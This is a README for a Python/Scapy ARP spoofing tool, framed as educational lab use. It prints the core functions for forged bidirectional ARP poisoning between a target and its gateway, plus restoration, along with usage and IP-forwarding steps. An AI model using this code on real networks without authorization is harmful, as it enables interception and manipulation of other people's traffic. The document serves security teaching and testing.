# ARP Spoofer

A Python-based Layer 2 network security utility that demonstrates ARP cache manipulation between hosts on a local network.

The tool continuously sends crafted ARP replies to associate the attacker's MAC address with selected IP addresses, and restores the original ARP mappings when execution is interrupted.

## Features

* Resolve target IP addresses to their MAC addresses using ARP requests.
* Craft Ethernet and ARP packets using Scapy.
* Send forged ARP replies to selected hosts.
* Continuously maintain ARP cache poisoning between a target host and its gateway.
* Display the number of ARP packets sent during execution.
* Restore the original ARP mappings when the tool is interrupted with `CTRL+C`.
* Use Layer 2 packet transmission through Scapy's `sendp()`.

## Requirements

* Linux
* Python 3
* Scapy
* Root privileges
* Network access to the target local network

## Usage

Before running the tool, IP forwarding must be enabled if the machine is intended to operate as an intermediary between the target and gateway:

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

Run the tool with:

```bash
python3 arp_spoofer.py
```

The target and gateway addresses are currently defined in the source code:

```python
target_ip = "192.168.44.144"
gateway_ip = "192.168.44.2"
```

These values should be changed to match the authorized laboratory environment.

## Example

```text
root@kali:~# python3 arp_spoofer.py

[+] Packets sent: 2
[+] Packets sent: 4
[+] Packets sent: 6
[+] Packets sent: 8
```

The packet counter is updated continuously on the same terminal line.

Press `CTRL+C` to stop the tool and trigger ARP table restoration.

```text
^C
[+] Detected CTRL+C ... Restting ARP tables... Please wait.
```

## How It Works

The utility follows a simple workflow:

1. Resolve the MAC address associated with the target IP.
2. Construct an Ethernet frame addressed to the target MAC address.
3. Construct a forged ARP reply associating the spoofed IP with the attacker's MAC address.
4. Send the crafted packet at Layer 2.
5. Repeat the process in both directions between the target and gateway.
6. Continue until execution is interrupted.
7. Resolve the original MAC addresses and send corrective ARP replies.
8. Restore the original ARP mappings on both hosts.

## Technical Details

### MAC Address Resolution

The `get_mac()` function uses an ARP request combined with an Ethernet broadcast frame to discover the MAC address associated with an IP address:

```python
arp_request = scapy.ARP(pdst=ip)
arp_broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
arp_request_broadcast = arp_broadcast / arp_request
```

Scapy's `srp()` function sends the request and captures responses:

```python
scapy.srp(
    arp_request_broadcast,
    timeout=1,
    verbose=False
)
```

### ARP Spoofing

The `spoof()` function creates an Ethernet frame containing a forged ARP reply:

```python
packet = scapy.Ether(dst=target_mac) / scapy.ARP(
    op=2,
    pdst=target_ip,
    hwdst=target_mac,
    psrc=spoof_ip
)
```

The packet is transmitted using Scapy's Layer 2 transmission function:

```python
scapy.sendp(packet, verbose=False)
```

The `psrc` field contains the IP address being impersonated, while the Ethernet and ARP destination addresses identify the host receiving the forged reply.

### Bidirectional ARP Poisoning

The tool sends forged replies in both directions:

```text
Target
  ↑
  │  Target IP → Gateway MAC
  │
  │  Gateway IP → Attacker MAC
  │
Attacker
  │
  │  Target IP → Attacker MAC
  │
  ↓
Gateway
```

This allows the attacker's machine to position itself between the target and gateway at the ARP layer.

### ARP Restoration

When `CTRL+C` is detected, the `restore()` function retrieves the legitimate MAC addresses and sends corrective ARP replies:

```python
packet = scapy.Ether(dst=destination_mac) / scapy.ARP(
    op=2,
    pdst=destination_ip,
    hwdst=destination_mac,
    psrc=source_ip,
    hwsrc=source_mac
)
```

The corrective packet is transmitted four times to increase the likelihood that the correct ARP mapping is received and applied.

## Security Considerations

ARP spoofing can alter Layer 2 traffic flows and potentially place an unauthorized host between network devices. It can affect connectivity and, depending on the environment, expose or manipulate network traffic.

This tool should only be used in isolated laboratory environments or on networks and systems where you have explicit authorization to perform security testing.

Never use ARP spoofing against networks, hosts, or users without authorization.

## License

This project is provided for authorized security testing, network administration, and educational use.

---

## 👤 Maintained By
This project is developed and maintained by **FM ByteShift Software**

**Fernando Magalhães** CEO – FM ByteShift Software  
✉️ [contact@fmbyteshiftsoftware.com](mailto:contact@fmbyteshiftsoftware.com)  
🌐 [fmbyteshiftsoftware.com](https://fmbyteshiftsoftware.com) 
